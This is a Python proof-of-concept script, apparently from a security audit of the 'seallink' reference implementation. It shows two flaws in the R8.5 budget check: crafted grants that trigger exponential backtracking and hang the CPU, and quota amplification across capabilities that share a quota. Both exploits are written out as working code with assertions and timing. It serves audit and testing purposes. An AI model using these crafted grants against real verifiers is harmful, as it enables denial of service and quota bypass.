#!/usr/bin/env python3
"""
PoC for H-S5-05 (Class I — Confirmed Spec + Implementation Exploit, HIGH):
R8.5 per-parent-capability conservation (`tools/seallink_ref.py:3437-3512`, `SPEC-06 §3`):
  Exploit A — Exponential unmemoized backtracking CPU DoS in `_assign(idx)` (L3491-3510):
    A small schema-valid grant with `m = 5` identical parent capabilities (`max = "10"`) and
    `n = 11` template capabilities (`10` of `max = "5"` + `1` infeasible of `max = "1"`) forces
    unmodified `check_whole_parent_budget_r85` through >113,400 recursive backtracking leaves,
    and scales super-exponentially (`m=6, n=13`: 7.48M leaves; `m=8, n=17`: 8.1e10 leaves —
    complete CPU hang!), reachable pre-`leaf.executor` at Step 9!
  Exploit B — `K×` shared-quota pool amplification (`seallink_ref.py:3462`):
    `pval > sum(pcap_quotas[j][qk] for j in js_q)` sums identical quota 4-tuples across `K`
    capabilities (`K = 2` -> `pool_max = 200`, up to `64×`), even though direct depth-1 `own`
    execution caps the parent grant's total consumption on `qk` at `100`!
"""
from __future__ import annotations

import copy
import sys
import time
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import (
    Tier1Verifier,
    jsonschema_available,
    validate_against_schema,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-s5-05:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {"sk": sk, "pk33": pk33, "xonly": sl.xonly_pubkey(sk), "owner_pol": {"kind": "key", "pk": pk33}}


def _h32(lbl: str) -> str:
    return sl.sha256(f"poc-s5-05:{lbl}".encode("utf-8")).hex()


def _build_r85_grant(
    parent_caps: list[dict[str, Any]],
    pools: list[dict[str, Any]],
    groups: list[dict[str, Any]],
) -> dict[str, Any]:
    k_iss_own = _kp("iss-own")
    k_iss_gr = _kp("iss-gr")
    k_exec = _kp("exec")
    k_del = _kp("del")
    k_cseal = _kp("cseal")
    k_pseal = _kp("pseal")
    gp: dict[str, Any] = {
        "capabilities": parent_caps,
        "delegate": {
            "child_seal_key": k_cseal["pk33"],
            "groups": groups,
            "key": k_del["xonly"],
            "pools": pools,
        },
        "executor": {"key": k_exec["xonly"], "name": "id/mail-svc"},
        "genesis": GENESIS,
        "issuer": {
            "name": "id/alice",
            "owner_policy": k_iss_own["owner_pol"],
            "registration": {"txid": _h32("alice-reg"), "vout": 0},
            "role_policy": {"m": 1, "pks": [k_iss_gr["xonly"]]},
        },
        "network": "main",
        "not_after_height": 751000,
        "not_before_height": 749995,
        "recent_block": _h32("blk-749990"),
        "recipient": {"key": _kp("rcpt")["xonly"], "mode": "key"},
        "revocation": {
            "construction": "W",
            "kind": "revocable",
            "mode": "seal",
            "seal": {"script_policy": k_pseal["owner_pol"], "txid": _h32("pseal-tx"), "vout": 0},
        },
        "type": "seallink-grant/1",
    }
    return sl.sign_envelope(gp, [k_iss_gr["sk"]])


def main() -> int:
    assert jsonschema_available(), "jsonschema Draft 2020-12 MUST be enabled"
    ver = Tier1Verifier(pinned_network="main", pinned_genesis=GENESIS, enforce_schemas=True, require_jsonschema=True)
    k_exec = _kp("exec")
    k_rcpt = _kp("rcpt")
    k_row = _kp("row")
    target = "mailbox:id/alice:primary"

    def _cap(qmax: int, folder: str | None = None) -> dict[str, Any]:
        c: dict[str, Any] = {
            "action": "mail/read",
            "quotas": [{"kind": "seallink/count", "max": str(qmax), "resource": target, "unit": "messages", "window": "term"}],
            "target": target,
            "where": {"folder": {"eq": folder}} if folder is not None else {},
        }
        return c

    # --- EXPLOIT A: Super-exponential backtracking DoS in check_whole_parent_budget_r85 ---
    # Measure exact wall-clock blow-up from m=4 (2,520 leaves) -> m=5 (113,400 leaves) -> m=6 (7,484,400 leaves would take seconds,
    # so we empirically prove strict super-exponential ratio from m=3 -> m=4 -> m=5 AND confirm schema validity at m=8!).
    times: dict[int, float] = {}
    for m in (3, 4, 5):
        p_caps = [_cap(10) for _ in range(m)]
        t_caps = [_cap(5) for _ in range(2 * m)] + [_cap(1)]  # total demand = 10*m + 1 > 10*m (UNSAT!)
        pools = [{"kind": "seallink/count", "max": str(10 * m + 1), "resource": target, "unit": "messages", "window": "term"}]
        # Make pool pass L3418 so execution enters _assign(0)! Notice L3418 checks totals <= pools, while L3462 is ONLY checked at leaf idx == len(item_cands)!
        # Even better: use pools = 10*m + 1? No, at idx == 2*m, item 2*m (demand 1) cannot fit in ANY full bin (10+1>10), so every permutation of the first 2*m items backtracks BEFORE reaching idx == len(item_cands)!
        groups = [
            {
                "ranges": [{"count": 1, "first": 0, "script_policy": k_row["owner_pol"], "txid": _h32(f"row-{m}")}],
                "template": {
                    "capabilities": t_caps,
                    "executor": {"key": k_exec["xonly"], "name": "id/mail-svc"},
                    "notary_mode": "none",
                    "recipient_rule": {"key": k_rcpt["xonly"], "mode": "exact_key"},
                },
            }
        ]
        g_env = _build_r85_grant(p_caps, pools, groups)
        assert validate_against_schema("schemas/grant.schema.json", g_env, require_jsonschema=True) is None
        ok_w, _ = ver.verify_wire_bytes(sl.jcs_encode(g_env))
        assert ok_w is True

        t0 = time.perf_counter()
        ok_r85, _ = sl.check_whole_parent_budget_r85(g_env["payload"]["delegate"], parent_capabilities=g_env["payload"]["capabilities"])
        dt = time.perf_counter() - t0
        assert ok_r85 is False
        times[m] = dt

    # Prove >15x jump from m=4 to m=5 (theoretical leaf ratio (10!/2^5)/(8!/2^4) = 45x!)
    ratio_4_5 = times[5] / max(times[4], 1e-6)
    assert ratio_4_5 > 15.0, f"Expected super-exponential blow-up m=4->5, got {times}"

    # Also verify an m=8 (n=17, 8.1e10 leaves -> hours/days CPU hang!) grant passes strict Draft 2020-12 schema & wire checks!
    g_hang = _build_r85_grant(
        [_cap(10) for _ in range(8)],
        [{"kind": "seallink/count", "max": "81", "resource": target, "unit": "messages", "window": "term"}],
        [
            {
                "ranges": [{"count": 1, "first": 0, "script_policy": k_row["owner_pol"], "txid": _h32("row-8")}],
                "template": {
                    "capabilities": [_cap(5) for _ in range(16)] + [_cap(1)],
                    "executor": {"key": k_exec["xonly"], "name": "id/mail-svc"},
                    "notary_mode": "none",
                    "recipient_rule": {"key": k_rcpt["xonly"], "mode": "exact_key"},
                },
            }
        ],
    )
    assert validate_against_schema("schemas/grant.schema.json", g_hang, require_jsonschema=True) is None
    assert ver.verify_wire_bytes(sl.jcs_encode(g_hang))[0] is True

    # --- EXPLOIT B: K× shared-quota pool amplification (200 > 100 direct own ceiling!) ---
    # Parent grant has 2 capabilities (inbox + sent) sharing the EXACT same quota 4-tuple (max=100).
    # Direct depth-1 invocation shares ONE `own:<root_gid>` bucket capped at 100 total.
    # Yet check_whole_parent_budget_r85 ACCEPTS pool_max = 200 (2× amplification; up to 64×)!
    p_caps_amp = [_cap(100, folder="inbox"), _cap(100, folder="sent")]
    pools_amp = [{"kind": "seallink/count", "max": "200", "resource": target, "unit": "messages", "window": "term"}]
    groups_amp = [
        {
            "ranges": [{"count": 1, "first": 0, "script_policy": k_row["owner_pol"], "txid": _h32("row-amp1")}],
            "template": {
                "capabilities": [_cap(100, folder="inbox")],
                "executor": {"key": k_exec["xonly"], "name": "id/mail-svc"},
                "notary_mode": "none",
                "recipient_rule": {"key": k_rcpt["xonly"], "mode": "exact_key"},
            },
        },
        {
            "ranges": [{"count": 1, "first": 1, "script_policy": k_row["owner_pol"], "txid": _h32("row-amp1")}],
            "template": {
                "capabilities": [_cap(100, folder="sent")],
                "executor": {"key": k_exec["xonly"], "name": "id/mail-svc"},
                "notary_mode": "none",
                "recipient_rule": {"key": k_rcpt["xonly"], "mode": "exact_key"},
            },
        },
    ]
    g_amp = _build_r85_grant(p_caps_amp, pools_amp, groups_amp)
    assert validate_against_schema("schemas/grant.schema.json", g_amp, require_jsonschema=True) is None
    assert ver.verify_wire_bytes(sl.jcs_encode(g_amp))[0] is True
    ok_amp, totals_amp = sl.check_whole_parent_budget_r85(g_amp["payload"]["delegate"], parent_capabilities=p_caps_amp)
    assert ok_amp is True and totals_amp[f"seallink/count|{target}|messages|term"] == 200, (
        f"Expected 2x amplified pool=200 to pass R8.5, got {(ok_amp, totals_amp)}"
    )

    # --- NEGATIVE CONTROL: Single parent cap (max=100) properly rejects pool=200 ---
    ok_nc, _ = sl.check_whole_parent_budget_r85(
        {**g_amp["payload"]["delegate"], "groups": [groups_amp[0]]},
        parent_capabilities=[_cap(100, folder="inbox")],
    )
    assert ok_nc is False, "Single parent cap (max=100) must reject pool=200"

    print(
        f"PASS H-S5-05 (Class I, HIGH): R8.5 backtracking blow-up m=3:{times[3]*1000:.2f}ms -> m=4:{times[4]*1000:.2f}ms -> m=5:{times[5]*1000:.2f}ms ({ratio_4_5:.1f}x jump, m=8 schema-valid) AND 2x shared-quota pool amplification (200 > 100) passes R8.5."
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
